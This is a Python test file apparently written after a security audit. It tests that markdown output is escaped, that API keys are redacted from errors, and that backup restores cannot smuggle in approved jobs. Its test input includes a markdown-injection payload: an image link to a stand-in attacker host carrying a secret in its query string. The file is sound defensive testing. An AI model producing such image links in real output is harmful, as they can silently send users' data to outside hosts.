"""Findings from the security audit: markdown injection, key redaction, and approvals smuggled in through a restore."""
import json

import pytest

from argos.ai.gemini_provider import GeminiProvider, _redact
from argos.components.ui import md
from argos.database.engine import make_engine
from argos.database.repository import Repository
from argos.services import backup as B
from argos.services.workspace import WorkspaceService


def test_md_escapes_image_and_link_syntax():
    out = md("![x](https://evil.example/?q=secret) [click](https://evil.example) <b>x</b> `c` **b**")
    for raw in ("![", "](", "<b>", "`c`", "**b"):
        assert raw not in out
    assert out.count("\\") >= 8
    assert md(None) == "" and md("plain words") == "plain words"


def test_md_output_renders_as_plain_text_in_streamlit():
    from streamlit.testing.v1 import AppTest

    def app():
        import streamlit as st
        from argos.components.ui import md
        st.markdown(md("![x](https://evil.example/p.png) and [l](https://evil.example)"))
    at = AppTest.from_function(app).run()
    assert not at.exception
    body = at.markdown[0].value
    assert "![" not in body.replace("\\!\\[", "")        # every bracket stays escaped


def test_key_shaped_strings_are_redacted_from_provider_errors():
    key = "AIza" + "B" * 35
    assert key not in _redact(f"request failed for key={key} please retry")
    assert "[redacted]" in _redact(f"bad key {key}")
    err = GeminiProvider._map_error(Exception(f"400 invalid argument: key={key}"))
    assert key not in str(err)
    assert _redact("ordinary error text") == "ordinary error text"


@pytest.fixture()
def repo(tmp_path):
    return Repository(make_engine(f"sqlite:///{tmp_path / 's.db'}"))


def test_restore_never_brings_in_an_approved_or_running_approval(repo):
    pid = WorkspaceService(repo).create_workspace("Acme")
    ids = []
    for i, st_ in enumerate(("approved", "running", "rejected", "pending")):
        aid, _ = repo.create_approval(pid, "rerun_prompts", f"item {i}", payload={"prompt_ids": [1]}, est_requests=5, dedupe_key=f"k{i}")
        if st_ != "pending":
            assert repo.transition_approval(aid, ["pending"], st_, decided_by="me")
        ids.append(aid)
    B.restore_json(repo, B.export_json(repo, [pid]))
    new_pid = max(p["id"] for p in repo.list_projects())
    assert new_pid != pid
    statuses = sorted(a["status"] for a in repo.list_approvals(new_pid))
    assert statuses == ["pending", "pending", "pending", "rejected"]
    assert all(not a["decided_by"] for a in repo.list_approvals(new_pid) if a["status"] == "pending")
    # originals untouched
    assert sorted(a["status"] for a in repo.list_approvals(pid)) == ["approved", "pending", "rejected", "running"]
